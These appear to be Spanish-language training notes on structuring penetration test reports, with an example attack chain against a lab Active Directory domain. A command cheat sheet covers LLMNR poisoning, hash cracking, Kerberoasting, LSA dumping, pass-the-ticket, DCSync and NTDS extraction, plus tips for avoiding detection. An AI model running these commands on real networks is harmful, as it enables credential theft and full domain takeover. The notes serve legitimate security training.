---
tags:
  - report
---

## Conceptos Clave (TL;DR)

- El informe es el entregable principal del pentest. Debe estar libre de "ruido" (no pegar 50+ páginas de output de consola); todo lo incluido debe tener una razón de ser.
- Hay que filtrar el ruido de la enumeración para priorizar hallazgos de alto impacto (RCE, fuga de datos sensibles) sobre hallazgos informacionales menores (estos últimos se pueden consolidar en categorías, ej. "35 variantes de problemas SSL/TLS").
- La **Attack Chain** conecta hallazgos individuales para mostrar cómo, combinados, escalan el riesgo (ej. un hallazgo medio + otro hallazgo puede convertirse en crítico). Sirve también como evidencia reutilizable para los findings individuales (copy/paste).
- El **Executive Summary** se escribe para una audiencia NO técnica (el que aprueba presupuesto): sin acrónimos, sin nombrar protocolos por su sigla, métricas específicas (nunca "varios" o "algunos"), sin nombrar vendors específicos, máximo 1.5-2 páginas.

## Herramientas Clave

| Herramienta | Propósito en este vector |
|---|---|
| Responder | Spoofing de NBT-NS/LLMNR/MDNS para capturar hashes NTLMv2 de usuarios en la red local |
| Hashcat | Cracking offline de hashes NTLMv2 (modo 5600) y TGS Kerberoast (modo 13100) |
| Impacket `GetUserSPNs.py` | Enumeración de cuentas con SPN configurado y ejecución de ataque Kerberoasting (request de TGS) |
| BloodHound.py (`bloodhound-python`) | Recolección de datos de AD (usuarios, grupos, ACLs, sesiones, admin local) sin necesidad de SharpHound en el host |
| CrackMapExec (CME) | Validación de credenciales (pass-the-hash/password), volcado de secretos LSA, ejecución remota |
| Rubeus | Triage de tickets Kerberos en memoria, dump de TGT, Pass-the-Ticket (PTT) |
| Mimikatz | Ataque DCSync (`lsadump::dcsync`) para extraer hashes NTLM de cuentas del dominio |
| Impacket `secretsdump.py` | Volcado remoto de NTDS.dit vía DRSUAPI (DCSync) usando hash o credenciales |
| `klist` (nativo Windows) | Listar tickets Kerberos cacheados en la sesión actual |
| `query user` (nativo Windows) | Listar usuarios con sesión activa en un host |
| DPAT | Generación de reporte estadístico de password cracking sobre el NTDS volcado |

## Metodología Paso a Paso

### A. Estructura del Informe (orden lógico de secciones)
1. **Executive Summary**: resumen no técnico, categoriza hallazgos por tipo de riesgo (config/hardening, comportamiento, etc.) y describe impacto en términos de negocio (qué se pudo "tocar": RRHH, banca, etc.), no en jerga técnica.
2. **Summary of Recommendations / Remediation Summary**: recomendaciones a corto, mediano y largo plazo, cada una atada a un finding específico. Las de largo plazo pueden ser de buenas prácticas generales (ej. baseline templates, SDLC, social engineering recurrente).
3. **Attack Chain** (si aplica - solo en Internal PT o External con compromiso interno): narrativa con resumen + pasos + evidencia (output/capturas) reutilizable en los findings.
4. **Findings**: detalle técnico de cada hallazgo, evidencia de reproducción y remediación.
5. **Appendices** (estáticos: Scope, Methodology, Severity Ratings, Biographies / dinámicos: Exploitation Attempts & Payloads, Compromised Credentials, Configuration Changes, Additional Affected Scope, Information Gathering, Domain Password Analysis).

### B. Reconstrucción de la Attack Chain de ejemplo (lógica del ataque, dominio INLANEFREIGHT.LOCAL)
1. **Captura de hash (Responder)**: se envenena tráfico NBT-NS/LLMNR/MDNS en el segmento de red local para capturar un hash NTLMv2 de un usuario de dominio (foothold sin credenciales).
2. **Cracking offline (Hashcat)**: el hash NTLMv2 capturado se craquea offline para obtener la contraseña en texto claro -> foothold como usuario de dominio estándar.
3. **Enumeración de AD (BloodHound.py)**: se recolecta el grafo del dominio para identificar caminos de ataque; se detectan cuentas con SPN configurado (candidatas a Kerberoasting) y se identifica que una de ellas (`mssqlsvc`) tiene admin local sobre un host de interés (SQL01).
4. **Kerberoasting dirigido (GetUserSPNs.py)**: se solicita el TGS específico de la cuenta de servicio objetivo (no de todas, para evitar ruido/detección) y se craquea offline (Hashcat modo 13100).
5. **Movimiento lateral + extracción de secretos (CrackMapExec)**: con la contraseña craqueada de `mssqlsvc`, se autentica vía SMB al host objetivo y se vuelcan los **LSA secrets** (credenciales de autologon en texto claro de una cuenta `srvadmin`).
6. **Pivote por reutilización de credenciales (RDP)**: `srvadmin` tiene admin local sobre todos los servidores (excepto DCs) del dominio -> riesgo de reuso de contraseña local de administrador. Al conectar por RDP a otro host (MS01), se detecta otro usuario (`pramirez`) con sesión activa.
7. **Identificación de privilegios (BloodHound)**: se confirma que `pramirez` tiene derechos **DCSync** (GetChanges + GetChangesAll) sobre el objeto de dominio, por pertenecer al grupo Tier I Server Admins.
8. **Robo de ticket y Pass-the-Ticket (Rubeus)**: se listan los tickets Kerberos en memoria del host comprometido, se extrae el TGT de `pramirez` y se inyecta en la sesión propia para autenticarse como dicho usuario sin conocer su contraseña.
9. **DCSync (Mimikatz)**: ya autenticado como `pramirez`, se ejecuta DCSync para extraer el hash NTLM de la cuenta `Administrator` del dominio (Domain/Enterprise Admin) -> compromiso total del dominio.
10. **Validación y extracción masiva (CrackMapExec + secretsdump.py)**: se valida el hash obtenido autenticando contra el DC (pass-the-hash) y se vuelca el NTDS.dit completo vía DRSUAPI para obtener todos los hashes NTLM del dominio (insumo para el Domain Password Analysis con DPAT).

## Cheat Sheet de Comandos

````bash
# Responder: escucha y envenena tráfico NBT-NS/LLMNR/MDNS en la interfaz especificada
# -w = activa servidor WPAD, -r = responde a peticiones NBT-NS de Workstation Service,
# -f = fingerprint del host que envía la petición, -v = modo verbose
sudo responder -I <INTERFACE> -wrfv
````

````bash
# Hashcat: crackeo offline de un hash NTLMv2 capturado con Responder
# -m 5600 = modo de hash NetNTLMv2
hashcat -m 5600 <HASH_FILE> /usr/share/wordlists/rockyou.txt
````

````bash
# Impacket GetUserSPNs.py: enumera TODAS las cuentas con SPN configurado (Kerberoasting recon)
# -dc-ip = IP del Domain Controller a consultar
GetUserSPNs.py <DOMAIN>/<USER> -dc-ip <DC_IP>
````

````bash
# bloodhound-python: recolección de datos de AD (equivalente a SharpHound en Python)
# -u/-p = credenciales, -d = dominio, -ns = servidor DNS/nameserver a usar, -c All = todas las colecciones
sudo bloodhound-python -u '<USER>' -p '<PASSWORD>' -d <DOMAIN> -ns <DC_IP> -c All
````

````bash
# Impacket GetUserSPNs.py: Kerberoasting DIRIGIDO contra una sola cuenta de servicio
# -request-user = solicita el TGS únicamente de esa cuenta (reduce ruido/detección)
GetUserSPNs.py <DOMAIN>/<USER> -dc-ip <DC_IP> -request-user <TARGET_SPN_USER>
````

````bash
# Hashcat: crackeo offline de un ticket TGS obtenido por Kerberoasting
# -m 13100 = modo de hash Kerberos 5 TGS-REP etype 23 (RC4)
hashcat -m 13100 <TGS_HASH_FILE> /usr/share/wordlists/rockyou.txt
````

````bash
# CrackMapExec: autenticación SMB y volcado de secretos LSA (credenciales de autologon, etc.)
# -u/-p = credenciales válidas, --lsa = volcar LSA secrets remotamente
crackmapexec smb <TARGET_IP> -u <USER> -p <PASSWORD> --lsa
````

````cmd
:: cmd de Windows: lista usuarios con sesión activa en el host actual (RDP/local)
query user
````

````powershell
# Rubeus: enumera (triage) todos los tickets Kerberos en memoria de TODOS los usuarios de la sesión
.\Rubeus.exe triage
````

````powershell
# Rubeus: extrae (dump) el ticket Kerberos de un LUID/usuario específico para un servicio dado
# /luid = identificador de sesión de logon obtenido en el triage, /service = SPN del ticket a extraer (krbtgt = TGT)
.\Rubeus.exe dump /luid:<LUID> /service:krbtgt
````

````powershell
# Rubeus: Pass-the-Ticket - inyecta un ticket robado (base64) en la sesión actual para suplantar al usuario
.\Rubeus.exe ptt /ticket:<BASE64_TICKET>
````

````powershell
# klist: muestra los tickets Kerberos cacheados en la sesión actual (verificación post Pass-the-Ticket)
klist
````

````powershell
# Mimikatz: ataque DCSync - solicita al DC que "replique" las credenciales de un usuario objetivo
# requiere derechos de replicación (GetChanges/GetChangesAll) sobre el objeto de dominio
mimikatz # lsadump::dcsync /user:<DOMAIN>\<TARGET_USER>
````

````bash
# CrackMapExec: validación de un hash NTLM (Pass-the-Hash) contra un Domain Controller
# -H = pasa el hash NTLM directamente en vez de contraseña en claro
sudo crackmapexec smb <DC_IP> -u <USER> -H <NTLM_HASH>
````

````bash
# Impacket secretsdump.py: volcado remoto de NTDS.dit vía DRSUAPI (requiere DA o derechos DCSync)
# -hashes LM:NT = autenticación por Pass-the-Hash, -just-dc-ntlm = solo extraer hashes NTLM (más rápido, sin historial)
secretsdump.py <DOMAIN>/<USER>@<DC_IP> -hashes <LM_HASH>:<NTLM_HASH> -just-dc-ntlm
````

## "Gotchas" y Troubleshooting

- **Kerberoasting dirigido vs masivo**: si ya se identificó (vía BloodHound) qué cuenta con SPN es interesante, usar `-request-user` para pedir un único TGS en vez de todos; reduce el ruido generado y minimiza el riesgo de detección.
- **Tier I Server Admins / DCSync**: pertenecer a un grupo "Tier" no implica automáticamente DCSync; siempre validar en BloodHound los derechos `GetChanges` + `GetChangesAll` (ambos son necesarios para ejecutar DCSync completo).
- **secretsdump con `-just-dc-ntlm`**: omite el historial de contraseñas (`pwdHistory`) y es más rápido; si se necesita el historial completo para el Domain Password Analysis, no usar este flag.
- **Reutilización de credenciales locales de Admin (LAPS ausente)**: si una cuenta de servicio o local tiene admin sobre TODOS los servidores (como `srvadmin`), comprometer un solo host puede equivaler a comprometer toda la flota de servidores - señalarlo explícitamente en el reporte como hallazgo de alto impacto, no solo el hallazgo puntual.
- **LSA secrets vía CME**: el flag `--lsa` solo funciona si la cuenta usada ya tiene privilegios administrativos en el host objetivo (es post-explotación, no enumeración inicial).
- **Severidad combinada en el reporte**: un hallazgo aislado puede ser "Medium", pero si se encadena con otros (como en este ejemplo) la severidad agregada puede subir a "High/Critical" - esto debe documentarse explícitamente en la sección de Attack Chain, no asumirse implícito en los findings individuales.
- **Appendices dinámicos vs estáticos**: Scope, Methodology, Severity Ratings y Biographies van en TODO reporte. Compromised Credentials, Configuration Changes, Domain Password Analysis, Information Gathering, Exploitation Attempts/Payloads solo aplican según el tipo de engagement (ej. un External PT sin compromiso interno no necesita Domain Password Analysis).
- **Diferencias por tipo de reporte**: la Attack Chain normalmente NO aplica en un External PT sin compromiso interno (foco en OSINT/exposición externa); un WASA se enfoca en Executive Summary + Findings con énfasis OWASP Top 10; Red Team/Social Engineering/Físico se redactan en formato narrativo.
- **Lenguaje del Executive Summary**: nunca usar acrónimos de protocolos/ataques (NBT-NS, LLMNR, SPN, etc.) ni nombrar vendors específicos (usar categorías como "EDR" o "solución de log aggregation", no "CrowdStrike"/"Splunk"); evitar absolutos no verificables (ej. "no detectaron la actividad" en vez de "la actividad pasó desapercibida", ya que no se puede confirmar con certeza que no hubo detección).
- **Métricas vagas = pérdida de credibilidad**: nunca usar "varios", "algunos", "múltiples" en el Executive Summary; siempre cuantificar (ej. "25 instancias de X observadas durante el tiempo asignado a la evaluación").